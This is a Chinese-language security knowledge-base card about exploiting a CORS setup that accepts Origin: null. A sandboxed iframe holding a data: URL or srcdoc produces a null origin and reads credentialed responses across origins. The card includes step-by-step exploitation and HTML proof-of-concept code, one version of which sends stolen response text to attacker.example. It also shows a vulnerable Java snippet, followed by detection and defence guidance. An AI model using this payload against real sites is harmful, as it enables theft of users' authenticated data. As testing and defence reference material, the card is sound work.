---
id: web-generic-cors-null-origin-sandbox-iframe-read
title: 'CORS 允许 Origin: null 的绕过：sandbox iframe 承载 data:/srcdoc 制造 null 源，带凭证跨域读取响应'
type: scenario
domain: web
path: web/generic/cors
technique: cors-null-origin-sandbox-iframe-credentials-read
aliases:
- CORS null 源绕过
- Origin null CORS
- sandbox iframe CORS
- 'data: URL CORS 利用'
- srcdoc CORS
- 空源跨域读取
tags:
- cors
- null-origin
- sandbox
- iframe
- srcdoc
- data-uri
- same-site
- credentials
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V785
  verified_at: '2026-11-14T22:10:01+08:00'
  notes: '已对照原文与图01-18逐图核对：ACAO:*+ACAC:true被浏览器以CORS No Allow Credentials拒绝（图03-06）、反射Origin后端原样回填（图07/08）与HTTP/123456读取成功（图09）、Firefox/Chrome/Edge在SameSite=Lax下响应体为空（图10-12）、Lax表格（图14）、HTTPS下Set-Cookie SameSite=None;Secure（图15）、反射Origin HTTPS成功（图16）、sandbox iframe data: URL（图17）与srcdoc（图18）成功读到admin/123456，均与原文一致。原文为Java demo未标注版本，未设affected_versions。与reflect-origin卡为不同配置场景，不重复。未执行PoC（原文本地虚拟机实验）。'
---

## 一句话结论

当服务端把 `Origin: null` 也放行（`Access-Control-Allow-Origin: null` 且 `Access-Control-Allow-Credentials: true`）时，攻击者可以不用自己的域名：用带 `sandbox="allow-scripts ..."` 的 `<iframe>` 承载 `data:text/html,...` URL 或使用 `srcdoc` 属性，iframe 内文档是“不透明源”，其 Origin 序列化为 `null`。该页面里发起带 `withCredentials` 的 XHR/fetch，浏览器看到请求 Origin 是 `null`、响应 ACAO 也是 `null` 且允许凭证，就放行读取——攻击者由此在受害者登录态下跨域读取敏感数据。前提仍是目标 Cookie 可跨站发送（`SameSite=None; Secure`，即 HTTPS 场景）。

## 原理

- **null 是一种合法的 Origin 序列化值**：规范把非层级协议（`data:`、`file:` 等）以及 sandbox 后不带 `allow-same-origin` 的文档视为不透明源（opaque origin），在 CORS/Origin 头里序列化为字面量 `null`。
- **服务端为什么会允许 null**：开发者有时为了让本地 `file://` 页面、沙盒化 widget 或某些客户端内嵌页访问接口，把 `null` 加入 ACAO 白名单。但 `null` 不是“只有本地文件”能产生——任何攻击者都能用 sandbox iframe + `data:`/`srcdoc` 制造同样的 `null`，因此白名单里的 `null` 等价于对所有人开放。
- **放行条件与反射 Origin 相同**：必须是具体值 `null`（不能是 `*`）+ `Access-Control-Allow-Credentials: true`；攻击端 XHR 要 `withCredentials = true`（fetch 用 `credentials:'include'`），浏览器才会携带目标域 Cookie 并允许脚本读取响应体。
- **SameSite 限制**：现代浏览器默认 `SameSite=Lax`，跨站 iframe/AJAX 不发送 Cookie；原文实测在 HTTP 下利用弹窗显示“响应体为空”（失败），把站点改为 HTTPS 并把 Cookie 设为 `SameSite=None; Secure` 后利用成功。攻击页面与目标同站（可注册域相同）时也可能绕过 Lax 限制。
- **与反射 Origin 的区别**：反射 Origin 是“服务器把请求 Origin 原样回填”，任意域名都可打；本场景是“服务器只允许 null”，必须用 sandbox/data/srcdoc 才能产生匹配的 Origin，属于特定白名单配置下的绕过路径。两者 sink 都是带凭证读取响应，但触发条件与攻击端构造不同。
- **其他产生 null 的来源**：sandbox iframe（无 allow-same-origin）、`data:` URL、部分浏览器下的 `file://`、被序列化的 opaque origin；`about:blank` 通常继承父文档源，不能当 null 用。

## 触发条件

- 响应中 `Access-Control-Allow-Origin: null` 且 `Access-Control-Allow-Credentials: true`（或服务端把 null 加入等值白名单）。
- 目标接口在登录态下返回敏感数据，且不要求不可跨域获取的 CSRF token。
- 目标 Cookie 为 `SameSite=None; Secure`（HTTPS 站点）或攻击者从同站来源发起；否则跨站请求不带 Cookie。
- 若有预检（自定义头/JSON），OPTIONS 也需放行 null 源、方法与头。
- 攻击者能诱导受害者访问其控制页面（或注入 iframe）。

## 利用步骤

1. 基线测试：给目标接口发 `Origin: null`，看响应是否为 `Access-Control-Allow-Origin: null` + `Access-Control-Allow-Credentials: true`。
2. 检查会话 Cookie 的 SameSite/Secure 属性；若为 Lax 且非同站来源，先寻找 HTTPS+None 的 Cookie 或同站投放点。
3. 在攻击者页面放置 sandbox iframe：`src` 用 `data:text/html;charset=UTF-8,<script>...</script>`，或用 `srcdoc="<script>...</script>"`；sandbox 保留 `allow-scripts`，不要给 `allow-same-origin`（否则 Origin 不再是 null）。
4. iframe 内脚本用 `XMLHttpRequest`（`withCredentials=true`）或 fetch（`credentials:'include'`）请求目标接口，读取 `responseText` 并外带。
5. 在 HTTPS + SameSite=None 环境验证弹窗/外带数据；确认成功后停止。

## PoC

data: URL + sandbox iframe（原文实测成功）：

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms allow-modals"
        src="data:text/html;charset=UTF-8,<script>
  var xhttp = new XMLHttpRequest();
  xhttp.onreadystatechange = function () {
    if (this.readyState == 4 && this.status == 200) {
      alert('黑客已经拿到你的敏感信息----' + this.responseText);
      new Image().src = 'https://attacker.example/collect?d=' + encodeURIComponent(this.responseText);
    }
  };
  xhttp.open('GET', 'https://victim.example/info', true);
  xhttp.withCredentials = true;
  xhttp.send();
</script>"></iframe>
```

`srcdoc` 变体：

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms allow-modals"
        srcdoc="<script>
  var xhttp = new XMLHttpRequest();
  xhttp.onreadystatechange = function () {
    if (this.readyState == 4 && this.status == 200) { alert(this.responseText); }
  };
  xhttp.open('GET', 'https://victim.example/info', true);
  xhttp.withCredentials = true;
  xhttp.send();
</script>"></iframe>
```

服务端易受攻击配置（示意）：

```java
String origin = req.getHeader("Origin");
if (origin != null) {
    resp.setHeader("Access-Control-Allow-Origin", origin);   // origin 为 "null" 时同样回填
    resp.setHeader("Access-Control-Allow-Credentials", "true");
}
```

预期：目标登录态下，iframe 内脚本读到接口响应（如用户名/口令/资料）并弹窗或外带；HTTP + SameSite=Lax 场景只得到空响应（被浏览器拦截 Cookie）。

## 变体与关联

- **反射任意 Origin + 凭证读取**：[[web-generic-cors-reflect-origin-credentials-read]]（服务器回填任意 Origin 的通用卡；本卡是只允许 null 时的专门绕过，均在 SameSite 前提下成立）。
- **null 的其他产生方式**：sandbox iframe（无 allow-same-origin）、`data:`/`file:` 页面、opaque origin；注意 `srcdoc` 与 `data:` 都需要 sandbox 才稳定为 null。
- **null 与 `*` 的差异**：`Access-Control-Allow-Origin: *` + credentials 会被浏览器直接拒绝（CVE 常见误配，但不可利用读响应）；`null` + credentials 则可利用。
- **SameSite 相关**：默认 Lax 使跨站 AJAX/iframe 不带 Cookie；`SameSite=None` 必须配合 `Secure`（HTTPS）。可结合同站子域投放/HTML 上传获得同站来源。
- **关联卡**：[[web-generic-cors-options-preflight-authz-oracle]]（预检放行枚举）、CSRF 卡（不能读响应时的盲打写操作）。

## 检测与防御

- **配置**：ACAO 使用严格白名单（完整 scheme+host+port），**绝不把 `null` 加入白名单**；仅在必要时返回 `Access-Control-Allow-Credentials: true`；响应加 `Vary: Origin`。
- **Cookie**：会话 Cookie 使用 `SameSite=Lax/Strict`；需要跨站时用 `SameSite=None; Secure` 并评估风险；敏感接口增加二次认证/CSRF token。
- **检测**：响应中出现 `Access-Control-Allow-Origin: null`；请求 Origin 为字面量 `null` 且带凭证并被放行；同一接口被大量 null 源请求；页面出现 sandbox iframe + data/srcdoc 的组合载荷（前端监控）。
- **分析侧**：测试 CORS 时除任意 Origin 外，务必单独测试 `Origin: null`；看到 ACAO 为 null 时按“可利用”处理而不是“配置为本地文件专用”。
